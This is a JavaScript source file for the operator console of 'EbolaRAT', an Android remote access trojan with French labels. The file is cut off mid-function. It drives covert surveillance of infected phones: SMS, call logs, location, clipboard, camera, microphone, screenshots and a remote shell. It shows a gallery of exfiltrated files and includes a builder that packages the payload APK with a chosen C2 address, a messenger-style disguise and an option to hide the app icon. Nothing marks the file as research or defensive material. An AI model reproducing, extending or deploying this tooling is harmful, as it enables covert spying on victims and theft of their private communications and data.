/* EbolaRAT Console — logique client (aucune dependance, polling simple). */
(() => {
  'use strict';

  const POLL_MS = 1800;
  const MAX_EVENTS = 500;
  const MAX_FEED_NODES = 260;

  const ACTION_LABELS = {
    deviceinfo: 'Informations de l’appareil',
    getip: 'Adresse IP',
    getmacaddress: 'Adresse MAC',
    getsimdetails: 'Carte SIM',
    getclipdata: 'Presse-papiers',
    camlist: 'Liste des caméras',
    getlocation: 'Localisation',
    'getlocation-result': 'Localisation',
    getsms: 'SMS',
    'getsms-data': 'SMS',
    getcalllogs: 'Journal d’appels',
    'getcalllogs-data': 'Journal d’appels',
    getnotifications: 'Notifications',
    'getnotifications-data': 'Notifications',
    clearnotifications: 'Notifications',
    startaudio: 'Audio',
    stopaudio: 'Audio',
    'stopaudio-data': 'Audio',
    startvideo: 'Vidéo',
    stopvideo: 'Vidéo',
    'stopvideo-data': 'Vidéo',
    takepic: 'Photo',
    'takepic-image': 'Photo',
    screenshot: 'Capture d’écran',
    'screenshot-image': 'Capture d’écran',
    shell: 'Shell',
    'shell-result': 'Shell',
    vibrate: 'Vibration',
    bye: 'Déconnexion',
    error: 'Erreur',
  };

  const KIND_LABELS = {
    image: 'Image',
    screenshot: 'Capture d’écran',
    audio: 'Audio',
    video: 'Vidéo',
    file: 'Fichier',
  };

  const STATE_LABELS = {
    ACTIVE: 'En ligne',
    AUTHENTICATED: 'Connecté',
    CONNECTING: 'Connexion',
    DISCONNECTED: 'Déconnecté',
  };

  const SYSTEM_TYPES = new Set([
    'session_created', 'session_authenticated', 'session_closed',
    'server_started', 'server_stopped', 'pending_commands_flushed',
  ]);

  const $ = (sel, root = document) => root.querySelector(sel);
  const $$ = (sel, root = document) => Array.from(root.querySelectorAll(sel));
  const el = (id) => document.getElementById(id);

  // --- etat memoire --------------------------------------------------------
  let state = null;
  let events = [];
  const seenIds = new Set();
  let lastEventId = 0;
  let selectedClientId = null;
  let view = 'overview';
  let activeTab = 'conversation';
  let booted = false;
  let polling = false;
  let pollTimer = null;
  let kickRequested = false;
  let failures = 0;
  let lastClientsSig = '';
  let lastShellOn = null;
  let lastFilesSig = '';
  const knownClients = new Map();

  // --- etat compilation APK ------------------------------------------------
  let buildTimer = null;
  let buildFetching = false;
  let buildState = null;
  let buildUploading = false;
  let buildSubmitting = false;
  let buildIconToken = null;
  let buildJobRenderKey = '';
  let buildAvailabilitySig = '';
  let buildArtifactsSig = '';
  let buildLogText = '';
  let buildTokens = [];
  let tokenHistorySig = '';
  let activeServerToken = '';

  // --- etat bot Telegram supervise ----------------------------------------
  let botTimer = null;
  let botFetching = false;
  let botState = null;
  let botActionBusy = false;
  let botMetaKey = '';
  let botLogText = '';

  // --- helpers -------------------------------------------------------------
  function makeEl(tag, className, text) {
    const node = document.createElement(tag);
    if (className) node.className = className;
    if (text !== undefined && text !== null) node.textContent = text;
    return node;
  }

  function formatBytes(value) {
    let n = Number(value) || 0;
    if (n < 1024) return `${n} o`;
    const units = ['Ko', 'Mo', 'Go', 'To'];
    let idx = 0;
    n /= 1024;
    while (n >= 1024 && idx < units.length - 1) {
      n /= 1024;
      idx += 1;
    }
    return `${n.toLocaleString('fr-FR', { maximumFractionDigits: 1 })} ${units[idx]}`;
  }

  function formatTime(ts) {
    try {
      return new Date(ts * 1000).toLocaleTimeString('fr-FR', { hour12: false });
    } catch (err) {
      return '';
    }
  }

  function formatDate(ts) {
    try {
      return new Date(ts * 1000).toLocaleString('fr-FR', {
        day: '2-digit', month: '2-digit', hour: '2-digit', minute: '2-digit',
      });
    } catch (err) {
      return '';
    }
  }

  function shortId(id) {
    if (!id) return '—';
    const text = String(id);
    return text.length > 12 ? `${text.slice(0, 8)}…` : text;
  }

  function clientName(info) {
    if (!info) return 'Client';
    if (info.label) return info.label;
    if (info.model && info.model !== '-') return info.model;
    return shortId(info.client_id);
  }

  function initials(info) {
    const name = clientName(info);
    const match = name.match(/[A-Za-zÀ-ÿ0-9]/);
    return (match ? match[0] : '?').toUpperCase();
  }

  function actionLabel(action) {
    const key = String(action || '').toLowerCase();
    return ACTION_LABELS[key] || action || 'Réponse';
  }

  function friendlyCloseReason(reason) {
    const raw = String(reason || '').trim();
    if (!raw || raw === 'aucun') return '';
    const low = raw.toLowerCase();
    if (low.includes('software_caused_connection_abort')) return 'socket coupée par Android (veille/Doze)';
    if (low.includes('timeout_lecture')) return 'timeout de lecture (plus de ping)';
    if (low.includes('reseau_perdu')) return 'réseau perdu';
    if (low.includes('serveur_ferme')) return 'serveur fermé';
    if (low.includes('stop_client')) return 'client arrêté';
    if (low.includes('hello_nack')) return 'reconnexion refusée (session en double ou token)';
    return raw;
  }

  function formatDiag(diag) {
    const keys = ['age', 'locks', 'svc', 'pid', 'imp', 'batt', 'sav', 'idle', 'scr',
      'ds', 'net', 'pongAge', 'rxAge', 'trace'];
    let text = String(diag || '').trim().replace(/^_+/, '');
    for (const key of keys) {
      text = text.replace(new RegExp(`_+(?=${key}=)`, 'g'), '\n');
    }
    return text;
  }

  function kindLabel(kind) {
    const key = String(kind || '').toLowerCase();
    return KIND_LABELS[key] || (kind ? String(kind) : 'Fichier');
  }

  function fileUrl(name, download) {
    const base = `/files/${encodeURIComponent(name)}`;
    return download ? `${base}?download=1` : base;
  }

  function toast(message, kind = 'info') {
    const box = el('toasts');
    while (box.children.length >= 4) box.firstElementChild.remove();
    const node = makeEl('div', `toast toast-${kind}`, message);
    box.appendChild(node);
    window.setTimeout(() => {
      node.classList.add('is-leaving');
      window.setTimeout(() => node.remove(), 220);
    }, kind === 'error' ? 6000 : 3800);
  }

  async function copyText(text) {
    try {
      if (navigator.clipboard && window.isSecureContext) {
        await navigator.clipboard.writeText(text);
        return true;
      }
    } catch (err) {
      /* fallback ci-dessous */
    }
    try {
      const area = document.createElement('textarea');
      area.value = text;
      area.setAttribute('readonly', '');
      area.className = 'sr-only';
      document.body.appendChild(area);
      area.select();
      const ok = document.execCommand('copy');
      area.remove();
      return ok;
    } catch (err) {
      return false;
    }
  }

  function setBusy(btn, busy) {
    if (!btn) return;
    if (busy) {
      btn.dataset.busy = '1';
      btn.disabled = true;
    } else {
      delete btn.dataset.busy;
    }
  }

  // --- appels API ----------------------------------------------------------
  async function api(path, options = {}) {
    const opts = {
      method: options.method || 'GET',
      credentials: 'same-origin',
      headers: { 'X-Requested-With': 'ebola-console' },
    };
    if (options.body !== undefined) {
      opts.headers['Content-Type'] = 'application/json';
      opts.body = JSON.stringify(options.body);
    }
    let res;
    try {
      res = await fetch(path, opts);
    } catch (err) {
      throw new Error('Connexion à la console impossible');
    }
    let data = null;
    try {
      data = await res.json();
    } catch (err) {
      data = null;
    }
    if (res.status === 401) throw new Error('Authentification requise : rechargez la page.');
    if (!res.ok) throw new Error((data && data.error) || `Erreur HTTP ${res.status}`);
    if (!data || data.ok !== true) throw new Error((data && data.error) || 'Action refusée');
    return data;
  }

  // --- clients / sessions --------------------------------------------------
  function aliveClients() {
    return state ? state.sessions.filter((s) => s.alive) : [];
  }

  function sessionForClient(clientId) {
    if (!state || !clientId) return null;
    return state.sessions.find((s) => s.client_id === clientId && s.alive) || null;
  }

  function currentSession() {
    return selectedClientId ? sessionForClient(selectedClientId) : null;
  }

  function currentClient() {
    if (!selectedClientId) return null;
    return sessionForClient(selectedClientId) || knownClients.get(selectedClientId) || null;
  }

  function usableSession() {
    const session = currentSession();
    return session && !session.shell ? session : null;
  }

  function rememberClients(sessions) {
    for (const session of sessions || []) {
      if (!session.client_id) continue;
      const previous = knownClients.get(session.client_id) || {};
      knownClients.set(session.client_id, Object.assign({}, previous, session));
    }
  }

  // --- rendu en-tete / vue d'ensemble --------------------------------------
  function updateHeader() {
    const srv = state.server;
    const pill = el('server-pill');
    pill.classList.toggle('pill-on', srv.running);
    pill.classList.toggle('pill-off', !srv.running);
    pill.title = srv.last_error || '';
    el('server-pill-text').textContent = srv.running ? 'En ligne' : 'Arrêté';
    el('server-addr').textContent = (srv.host && srv.port) ? `${srv.host}:${srv.port}` : '—';

    const alive = aliveClients().length;
    el('count-clients').textContent = String(alive);
    el('count-pending').textContent = String(srv.pending_commands || 0);
    el('side-files').textContent = String(srv.dumps_files || 0);
    el('side-dumps-size').textContent = formatBytes(srv.dumps_size_bytes || 0);
    el('side-disk').textContent = srv.disk_free_bytes == null ? '—' : formatBytes(srv.disk_free_bytes);
    el('nav-files-count').textContent = String(srv.dumps_files || 0);

    const serverButtons = [
      ['btn-srv-start', !srv.running],
      ['btn-srv-restart', srv.running],
      ['btn-srv-stop', srv.running],
    ];
    for (const [id, enabled] of serverButtons) {
      const btn = el(id);
      btn.disabled = !enabled || btn.dataset.busy === '1';
    }

    el('ov-clients').textContent = String(alive);
    el('ov-clients-sub').textContent = alive ? `${alive} en ligne` : 'Aucun client connecté';
    const active = srv.active;
    el('ov-active').textContent = active
      ? (active.label || active.model || shortId(active.client_id))
      : 'Aucun';
    el('ov-active-sub').textContent = active
      ? `${active.model || '—'} · ${active.addr || '—'}`
      : 'Sélectionnez un client dans la liste';
    el('ov-pending').textContent = String(srv.pending_commands || 0);
    el('ov-dumps').textContent = formatBytes(srv.dumps_size_bytes || 0);
    const files = srv.dumps_files || 0;
    el('ov-dumps-sub').textContent = `${files} fichier${files > 1 ? 's' : ''}`;
  }

  function clientsSignature() {
    const rows = aliveClients().map((s) => [
      s.session_id, s.client_id, s.label, s.model, s.addr, s.is_active, s.alive,
    ]);
    return JSON.stringify([selectedClientId, view, rows]);
  }

  function renderClientList(force = false) {
    const signature = clientsSignature();
    if (!force && signature === lastClientsSig) return;
    lastClientsSig = signature;
    const sessions = aliveClients();
    const query = el('client-search').value.trim().toLowerCase();
    const filtered = sessions.filter((s) => {
      if (!query) return true;
      const hay = [s.label, s.model, s.addr, s.client_id, s.index].filter(Boolean).join(' ').toLowerCase();
      return hay.includes(query);
    });
    el('clients-count').textContent = String(sessions.length);
    const list = el('client-list');
    list.textContent = '';
    for (const session of filtered) {
      const item = document.createElement('li');
      const btn = makeEl('button', 'client-item');
      btn.type = 'button';
      if (view === 'client' && selectedClientId === session.client_id) {
        btn.classList.add('is-selected');
      }
      btn.dataset.clientId = session.client_id || '';
      btn.dataset.sessionId = session.session_id || '';
      btn.setAttribute('aria-label', `Sélectionner ${clientName(session)}`);
      const avatar = makeEl('span', 'avatar', initials(session));
      avatar.setAttribute('aria-hidden', 'true');
      btn.appendChild(avatar);
      const main = makeEl('span', 'client-item-main');
      main.appendChild(makeEl('span', 'client-item-name', clientName(session)));
      main.appendChild(makeEl('span', 'client-item-sub', `${session.model || '—'} · ${session.addr || '—'}`));
      btn.appendChild(main);
      const side = makeEl('span', 'client-item-side');
      if (session.is_active) side.appendChild(makeEl('span', 'tag-active', 'Sélectionné'));
      const dot = makeEl('span', `dot ${session.alive ? 'dot-on' : 'dot-off'}`);
      dot.title = session.alive ? 'En ligne' : 'Hors ligne';
      side.appendChild(dot);
      side.appendChild(makeEl('span', 'client-index', `#${session.index ?? '—'}`));
      btn.appendChild(side);
      item.appendChild(btn);
      list.appendChild(item);
    }
    const empty = el('client-empty');
    if (sessions.length === 0) {
      empty.hidden = false;
      empty.textContent = 'Aucun client connecté pour l’instant.';
    } else if (filtered.length === 0) {
      empty.hidden = false;
      empty.textContent = 'Aucun client ne correspond à ce filtre.';
    } else {
      empty.hidden = true;
    }
  }

  // --- vue client ----------------------------------------------------------
  function updateClientHeader() {
    if (!selectedClientId) return;
    const info = currentClient();
    const session = currentSession();
    if (!info) return;
    el('client-avatar').textContent = initials(info);
    el('client-name').textContent = clientName(info);
    const stateEl = el('client-state');
    if (session) {
      stateEl.textContent = STATE_LABELS[session.state] || 'En ligne';
      stateEl.className = 'pill pill-on';
    } else {
      stateEl.textContent = 'Hors ligne';
      stateEl.className = 'pill pill-off';
    }
    el('client-active-badge').hidden = !(session && session.is_active);
    el('client-shell-badge').hidden = !(session && session.shell);

    const reconnectCount = Number(info.reconnects || 0) || 0;
    const closeReason = info.last_close_reason || '';
    const reconnectBadge = el('client-reconnect-badge');
    if (reconnectCount > 0) {
      const cause = friendlyCloseReason(closeReason);
      reconnectBadge.hidden = false;
      reconnectBadge.textContent = `Reconnexions : ${reconnectCount}`;
      reconnectBadge.title = cause ? `Dernière coupure : ${cause}` : 'Reconnexions automatiques du client';
    } else {
      reconnectBadge.hidden = true;
      reconnectBadge.title = '';
    }

    const diagRaw = String(info.diag || '');
    const diagBox = el('client-diag');
    if (diagRaw) {
      const cause = friendlyCloseReason(closeReason);
      diagBox.hidden = false;
      el('client-diag-summary').textContent = `Diagnostic de connexion${cause ? ` — ${cause}` : ''}`;
      const diagText = formatDiag(diagRaw);
      if (el('client-diag-text').textContent !== diagText) {
        el('client-diag-text').textContent = diagText;
      }
    } else {
      diagBox.hidden = true;
      el('client-diag-text').textContent = '';
    }

    const model = (info.model && info.model !== '-') ? info.model : 'Modèle inconnu';
    const addr = (info.addr && info.addr !== '-') ? info.addr : 'adresse inconnue';
    el('client-sub').textContent = `${model} · ${addr}`;
    const sessionId = (session && session.session_id) || info.session_id || '—';
    el('client-ids').textContent = `client ${info.client_id || '—'} · session ${sessionId}`;
    el('client-offline-note').hidden = !!session;

    const editing = !el('label-form').hidden;
    el('btn-label-edit').hidden = editing;
    el('btn-label-edit').disabled = !session;
    el('btn-label-clear').hidden = editing || !session || !info.label;
    const disconnectBtn = el('btn-disconnect');
    disconnectBtn.disabled = !session || disconnectBtn.dataset.busy === '1';
  }

  function updateShellPanel() {
    const session = currentSession();
    const online = !!session;
    const shellOn = !!(session && session.shell);
    el('shell-inactive').hidden = shellOn;
    el('shell-active').hidden = !shellOn;
    const enterBtn = el('btn-shell-enter');
    enterBtn.disabled = !online || enterBtn.dataset.busy === '1';
    enterBtn.title = online ? '' : 'Client hors ligne';
    el('shell-input').disabled = !online || !shellOn;
    el('shell-send').disabled = !online || !shellOn || el('shell-send').dataset.busy === '1';
    const exitBtn = el('btn-shell-exit');
    exitBtn.disabled = !online || !shellOn || exitBtn.dataset.busy === '1';
  }

  function updateActionAvailability() {
    const session = currentSession();
    const online = !!session;
    const shellOn = !!(session && session.shell);
    const usable = online && !shellOn;
    el('actions-note').textContent = !online
      ? (selectedClientId ? 'Client hors ligne' : '')
      : (shellOn ? 'Shell actif — actions en pause' : '');
    for (const btn of $$('.action')) {
      btn.disabled = !usable || btn.dataset.busy === '1';
    }
    for (const id of ['notif-count', 'camera-index', 'vibrate-count']) {
      el(id).disabled = !usable;
    }
    const rawInput = el('raw-input');
    const rawSend = el('raw-send');
    rawInput.disabled = !usable;
    rawSend.disabled = !usable || rawSend.dataset.busy === '1';
    updateShellPanel();
  }

  function showLabelForm() {
    const info = currentClient();
    if (!info || !currentSession()) return;
    el('label-form').hidden = false;
    el('label-input').value = info.label || '';
    updateClientHeader();
    el('label-input').focus();
    el('label-input').select();
  }

  function hideLabelForm() {
    el('label-form').hidden = true;
    updateClientHeader();
  }

  // --- feeds / rendu des evenements ----------------------------------------
  const nearBottom = (node) => (node.scrollHeight - node.scrollTop - node.clientHeight) < 90;

  function scrollToBottom(node) {
    node.scrollTop = node.scrollHeight;
  }

  function appendClientTag(head, ev) {
    const info = knownClients.get(ev.client_id)
      || (ev.session ? Object.assign({ client_id: ev.client_id }, ev.session) : { client_id: ev.client_id });
    head.appendChild(makeEl('span', 'ev-global-tag', clientName(info)));
  }

  function makeCopyButton(text) {
    const btn = makeEl('button', 'ev-copy', 'Copier');
    btn.type = 'button';
    btn.addEventListener('click', async () => {
      const ok = await copyText(text);
      btn.textContent = ok ? 'Copié' : 'Échec';
      btn.classList.toggle('is-done', ok);
      window.setTimeout(() => {
        btn.textContent = 'Copier';
        btn.classList.remove('is-done');
      }, 1400);
    });
    return btn;
  }

  function buildSystemNode(ev) {
    let text = '';
    const info = knownClients.get(ev.client_id)
      || (ev.session ? Object.assign({ client_id: ev.client_id }, ev.session) : null);
    const name = clientName(info);
    switch (ev.type) {
      case 'session_created':
        return null;
      case 'session_authenticated': {
        const count = Number(ev.reconnect_count || 0) || 0;
        const cause = friendlyCloseReason(ev.last_close_reason || '');
        const parts = [count > 0
          ? `Client reconnecté : ${name} (reconnexion n°${count})`
          : `Client connecté : ${name}`];
        if (count === 0) {
          if (info && info.model && info.model !== '-') parts.push(info.model);
          if (info && info.addr && info.addr !== '-') parts.push(info.addr);
        }
        if (cause) parts.push(cause);
        text = parts.join(' · ');
        break;
      }
      case 'session_closed':
        text = `Client déconnecté : ${name}`;
        break;
      case 'server_started':
        text = `Serveur démarré sur ${ev.host || '—'}:${ev.port || '—'}`;
        break;
      case 'server_stopped':
        text = 'Serveur arrêté';
        break;
      case 'pending_commands_flushed':
        text = `${ev.count || 0} commande(s) en attente livrée(s) à ${name}`;
        break;
      default:
        return null;
    }
    const row = makeEl('div', 'ev ev-system');
    row.appendChild(makeEl('span', 'ev-time', formatTime(ev.ts)));
    row.appendChild(makeEl('span', '', text));
    return row;
  }

  function buildFileEventNode(ev, global) {
    const file = ev.file || '';
    const kind = String(ev.kind || 'File').toLowerCase();
    const card = makeEl('article', 'ev ev-file');
    const head = makeEl('div', 'ev-head');
    head.appendChild(makeEl('span', 'ev-kind', kindLabel(kind)));
    if (global) appendClientTag(head, ev);
    head.appendChild(makeEl('time', 'ev-time', formatTime(ev.ts)));
    card.appendChild(head);

    if (file) {
      const url = fileUrl(file, false);
      if (kind === 'image' || kind === 'screenshot') {
        const box = makeEl('div', 'ev-media');
        const link = makeEl('a');
        link.href = url;
        link.target = '_blank';
        link.rel = 'noopener noreferrer';
        const img = makeEl('img');
        img.src = url;
        img.alt = kindLabel(kind);
        img.loading = 'lazy';
        link.appendChild(img);
        box.appendChild(link);
        card.appendChild(box);
      } else if (kind === 'video') {
        const box = makeEl('div', 'ev-media');
        const video = makeEl('video');
        video.controls = true;
        video.preload = 'metadata';
        video.src = url;
        box.appendChild(video);
        card.appendChild(box);
      } else if (kind === 'audio') {
        const box = makeEl('div', 'ev-media');
        const audio = makeEl('audio');
        audio.controls = true;
        audio.preload = 'none';
        audio.src = url;
        box.appendChild(audio);
        card.appendChild(box);
      }
    }

    const row = makeEl('div', 'ev-filedl');
    row.appendChild(makeEl('span', 'file-name', file || 'fichier inconnu'));
    row.appendChild(makeEl('span', '', formatBytes(ev.size || 0)));
    if (file) {
      const link = makeEl('a', '', 'Télécharger');
      link.href = fileUrl(file, true);
      link.setAttribute('download', file);
      row.appendChild(link);
    }
    card.appendChild(row);
    return card;
  }

  function buildEventNode(ev, global) {
    const type = ev.type || '';
    if (SYSTEM_TYPES.has(type)) return buildSystemNode(ev);

    if (type === 'command') {
      const card = makeEl('article', 'ev ev-command');
      const head = makeEl('div', 'ev-head');
      head.appendChild(makeEl('span', 'ev-kind', 'Commande'));
      if (global) appendClientTag(head, ev);
      head.appendChild(makeEl('span', 'ev-action', 'Web'));
      head.appendChild(makeEl('time', 'ev-time', formatTime(ev.ts)));
      if (ev.command && !global) head.appendChild(makeCopyButton(ev.command));
      card.appendChild(head);
      card.appendChild(makeEl('code', 'ev-cmd', ev.command || ''));
      let note = '';
      if (ev.queued) note = ev.message || 'Commande mise en attente de reconnexion.';
      else if (ev.shell) note = 'Envoyée au shell du client.';
      if (note) card.appendChild(makeEl('div', 'ev-note', note));
      return card;
    }

    if (type === 'broadcast') {
      const card = makeEl('article', 'ev ev-broadcast');
      const head = makeEl('div', 'ev-head');
      head.appendChild(makeEl('span', 'ev-kind', 'Diffusion'));
      head.appendChild(makeEl('time', 'ev-time', formatTime(ev.ts)));
      if (ev.command) head.appendChild(makeCopyButton(ev.command));
      card.appendChild(head);
      card.appendChild(makeEl('code', 'ev-cmd', ev.command || ''));
      const note = `${ev.sent ?? 0}/${ev.total ?? 0} client(s)`;
      card.appendChild(makeEl('div', 'ev-note', ev.message ? `${note} — ${ev.message}` : note));
      return card;
    }

    if (type === 'response') {
      const card = makeEl('article', 'ev ev-response');
      const head = makeEl('div', 'ev-head');
      head.appendChild(makeEl('span', 'ev-kind', actionLabel(ev.action)));
      if (global) appendClientTag(head, ev);
      head.appendChild(makeEl('time', 'ev-time', formatTime(ev.ts)));
      head.appendChild(makeCopyButton(ev.text || ''));
      card.appendChild(head);
      card.appendChild(makeEl('pre', 'ev-text', ev.text || '(réponse vide)'));
      return card;
    }

    if (type === 'file_saved') return buildFileEventNode(ev, global);
    return null;
  }

  function appendToFeed(container, node, maxNodes = MAX_FEED_NODES) {
    if (!node) return;
    const empty = container.querySelector('.feed-empty');
    if (empty) empty.remove();
    container.appendChild(node);
    while (container.children.length > maxNodes) container.firstElementChild.remove();
  }

  function collapseSessionEvents(list) {
    // Masque un "session_closed" suivi d'une reconnexion du meme client sous
    // 15 min : la ligne "Client reconnecte (n)" du evenement authenticated
    // resume la coupure et sa cause (Diag).
    const out = [];
    for (let i = 0; i < list.length; i += 1) {
      const ev = list[i];
      if (ev.type === 'session_closed' && ev.client_id) {
        let followedByReconnect = false;
        for (let j = i + 1; j < list.length; j += 1) {
          const next = list[j];
          if (next.type === 'session_authenticated' && next.client_id === ev.client_id) {
            if ((next.ts - ev.ts) <= 900) followedByReconnect = true;
            break;
          }
        }
        if (followedByReconnect) continue;
      }
      out.push(ev);
    }
    return out;
  }

  function rebuildFeed(container, list, builder, emptyText, preserveScroll = false) {
    const stick = preserveScroll ? nearBottom(container) : true;
    const previousTop = container.scrollTop;
    container.textContent = '';
    let added = 0;
    for (const ev of list) {
      const node = builder(ev);
      if (node) {
        container.appendChild(node);
        added += 1;
      }
    }
    if (!added) container.appendChild(makeEl('div', 'feed-empty', emptyText));
    while (container.children.length > MAX_FEED_NODES) container.firstElementChild.remove();
    if (preserveScroll && !stick) container.scrollTop = previousTop;
    else scrollToBottom(container);
  }

  function rebuildGlobalFeed(preserveScroll = false) {
    rebuildFeed(
      el('feed-global'), collapseSessionEvents(events),
      (ev) => buildEventNode(ev, true),
      'Aucune activité récente.', preserveScroll,
    );
  }

  function rebuildClientFeed(preserveScroll = false) {
    if (!selectedClientId) return;
    const list = collapseSessionEvents(events.filter((ev) => ev.client_id === selectedClientId));
    rebuildFeed(
      el('feed-client'), list,
      (ev) => buildEventNode(ev, false),
      'Aucune activité pour ce client.', preserveScroll,
    );
  }

  function eventMatchesShell(ev) {
    const type = ev.type || '';
    if (type === 'command') return ev.shell === true;
    if (type === 'response') {
      const action = String(ev.action || '').toLowerCase();
      return action === 'shell' || action === 'shell-result';
    }
    return false;
  }

  function buildTerminalNode(ev) {
    if (ev.type === 'command' && ev.shell) {
      return makeEl('div', 'term-line term-cmd', `$ ${ev.command || ''}`);
    }
    if (ev.type === 'response') {
      const action = String(ev.action || '').toLowerCase();
      if (action === 'shell' || action === 'shell-result') {
        return makeEl('pre', 'term-out', ev.text || '');
      }
    }
    return null;
  }

  function rebuildShellOutput(forceScroll = true) {
    if (!selectedClientId) return;
    const terminal = el('shell-output');
    const stick = forceScroll || nearBottom(terminal);
    const list = events.filter((ev) => ev.client_id === selectedClientId && eventMatchesShell(ev));
    rebuildFeed(terminal, list, buildTerminalNode, 'Aucune sortie shell pour l’instant.');
    if (stick) scrollToBottom(terminal);
  }

  function isSessionSystemEvent(ev) {
    return !!(ev && (ev.type === 'session_authenticated' || ev.type === 'session_closed'));
  }

  function appendFreshEvents(fresh) {
    if (view === 'overview') {
      if (fresh.some(isSessionSystemEvent)) {
        rebuildGlobalFeed(true);
      } else {
        const feed = el('feed-global');
        const stick = nearBottom(feed);
        for (const ev of fresh) appendToFeed(feed, buildEventNode(ev, true));
        if (stick) scrollToBottom(feed);
      }
    }
    if (view === 'client' && selectedClientId) {
      if (activeTab === 'conversation') {
        const mine = fresh.filter((ev) => ev.client_id === selectedClientId);
        if (mine.some(isSessionSystemEvent)) {
          rebuildClientFeed(true);
        } else {
          const feed = el('feed-client');
          const stick = nearBottom(feed);
          for (const ev of mine) appendToFeed(feed, buildEventNode(ev, false));
          if (stick) scrollToBottom(feed);
        }
      } else if (activeTab === 'shell') {
        const terminal = el('shell-output');
        const stick = nearBottom(terminal);
        for (const ev of fresh) {
          if (ev.client_id !== selectedClientId) continue;
          appendToFeed(terminal, buildTerminalNode(ev));
        }
        if (stick) scrollToBottom(terminal);
      }
    }
  }

  function ingestEvents(batch) {
    const fresh = [];
    for (const ev of (batch && batch.events) || []) {
      if (!ev || typeof ev.id !== 'number' || seenIds.has(ev.id)) continue;
      seenIds.add(ev.id);
      events.push(ev);
      fresh.push(ev);
    }
    if (events.length > MAX_EVENTS) {
      const removed = events.splice(0, events.length - MAX_EVENTS);
      for (const ev of removed) seenIds.delete(ev.id);
    }
    if (fresh.length) appendFreshEvents(fresh);
    return fresh;
  }

  // --- fichiers ------------------------------------------------------------
  function buildFileCard(file) {
    const kind = String(file.kind || 'file').toLowerCase();
    const card = makeEl('article', 'file-card');
    const preview = makeEl('div', 'file-preview');
    const url = file.url;
    const downloadUrl = `${url}${url.includes('?') ? '&' : '?'}download=1`;

    if (kind === 'image' || kind === 'screenshot') {
      const link = makeEl('a');
      link.href = url;
      link.target = '_blank';
      link.rel = 'noopener noreferrer';
      const img = makeEl('img');
      img.src = url;
      img.alt = kindLabel(kind);
      img.loading = 'lazy';
      link.appendChild(img);
      preview.appendChild(link);
    } else if (kind === 'video') {
      const video = makeEl('video');
      video.controls = true;
      video.preload = 'metadata';
      video.src = url;
      preview.appendChild(video);
    } else if (kind === 'audio') {
      const audio = makeEl('audio');
      audio.controls = true;
      audio.preload = 'none';
      audio.src = url;
      preview.appendChild(audio);
    } else {
      preview.appendChild(makeEl('div', 'file-glyph', 'FICHIER'));
    }
    card.appendChild(preview);

    const meta = makeEl('div', 'file-meta');
    const top = makeEl('div', 'file-meta-top');
    top.appendChild(makeEl('span', 'file-kind', kindLabel(kind)));
    top.appendChild(makeEl('span', 'file-sub', `${formatBytes(file.size)} · ${formatDate(file.mtime)}`));
    meta.appendChild(top);
    const name = makeEl('span', 'file-name', file.name);
    name.title = file.name;
    meta.appendChild(name);
    card.appendChild(meta);

    const actions = makeEl('div', 'file-actions');
    const open = makeEl('a', 'btn', 'Ouvrir');
    open.href = url;
    open.target = '_blank';
    open.rel = 'noopener noreferrer';
    const download = makeEl('a', 'btn btn-primary', 'Télécharger');
    download.href = downloadUrl;
    download.setAttribute('download', file.name);
    actions.appendChild(open);
    actions.appendChild(download);
    card.appendChild(actions);
    return card;
  }

  function renderFiles(files) {
    const list = el('files-list');
    list.textContent = '';
    for (const file of files) list.appendChild(buildFileCard(file));
    el('files-empty').hidden = files.length > 0;
  }

  async function loadFiles() {
    try {
      const data = await api('/api/files');
      renderFiles(data.files || []);
      if (state) {
        lastFilesSig = `${state.server.dumps_files}:${state.server.dumps_size_bytes}`;
      }
    } catch (err) {
      toast(err.message, 'error');
    }
  }

  // --- compilation APK -----------------------------------------------------
  function previewApkName(raw, appName) {
    let name = (raw || '').trim();
    if (!name) {
      const base = String(appName || 'app').replace(/[^A-Za-z0-9]+/g, '_')
        .replace(/^_+|_+$/g, '').slice(0, 48) || 'app';
      name = `${base}.apk`;
    }
    name = name.replace(/\\/g, '/').split('/').pop().trim();
    if (!/\.apk$/i.test(name)) name += '.apk';
    let stem = name.slice(0, -4);
    stem = stem.replace(/[^A-Za-z0-9._-]+/g, '_').replace(/^[._-]+|[._-]+$/g, '') || 'app';
    if (stem.length > 70) stem = stem.slice(0, 70).replace(/[._-]+$/g, '') || 'app';
    return `${stem}.apk`;
  }

  function selectedBuildUi() {
    return el('build-ui-classic').checked ? 'classic' : 'messenger';
  }

  function updateBuildFormHints() {
    const ui = selectedBuildUi();
    el('build-visible-row').hidden = ui !== 'classic';
    const produced = previewApkName(el('build-apk-name').value, el('build-app-name').value.trim());
    el('build-apk-hint').textContent = `Fichier produit : ${produced}`;
  }

  function readBuildForm() {
    return {
      ip: el('build-ip').value.trim(),
      port: el('build-port').value.trim(),
      app_name: el('build-app-name').value.trim(),
      apk_name: el('build-apk-name').value.trim(),
      ui: selectedBuildUi(),
      visible_icon: el('build-visible-icon').checked,
    };
  }

  function saveBuildDefaults() {
    try {
      window.localStorage.setItem('ebola_build_form_v1', JSON.stringify(readBuildForm()));
    } catch (err) {
      /* localStorage indisponible : pas bloquant */
    }
  }

  function loadBuildDefaults() {
    try {
      const raw = window.localStorage.getItem('ebola_build_form_v1');
      if (!raw) return;
      const saved = JSON.parse(raw);
      if (!saved || typeof saved !== 'object') return;
      if (typeof saved.ip === 'string') el('build-ip').value = saved.ip;
      if (saved.port !== undefined && saved.port !== null) el('build-port').value = saved.port;
      if (typeof saved.app_name === 'string') el('build-app-name').value = saved.app_name;
      if (typeof saved.apk_name === 'string') el('build-apk-name').value = saved.apk_name;
      if (saved.ui === 'classic') el('build-ui-classic').checked = true;
      if (saved.ui === 'messenger') el('build-ui-messenger').checked = true;
      if (typeof saved.visible_icon === 'boolean') el('build-visible-icon').checked = saved.visible_icon;
    } catch (err) {
      /* donnees locales invalides : ignorer */
    }
  }

  function resetBuildIcon() {
    buildIconToken = null;
    el('build-icon-file').value = '';
    el('build-icon-preview').hidden = true;
    el('build-icon-img').removeAttribute('src');
    el('btn-icon-remove').hidden = true;
    el('build-icon-status').textContent = 'PNG ou JPG, 8 Mo max. Sans icône, l’icône par défaut est conservée.';
  }

  function updateBuildSubmitState() {
    const btn = el('build-submit');
    if (!btn) return;
    const unavailable = !!(buildState && buildState.availability && !buildState.availability.supported);
    const building = !!(buildState && buildState.building);
    btn.disabled = unavailable || building || buildUploading || buildSubmitting;
    btn.textContent = building ? 'Compilation en cours…' : 'Compiler l’APK';
  }

  async function uploadBuildIcon(file) {
    const type = (file.type || '').toLowerCase();
    let mime = type;
    if (!mime || mime === 'application/octet-stream') {
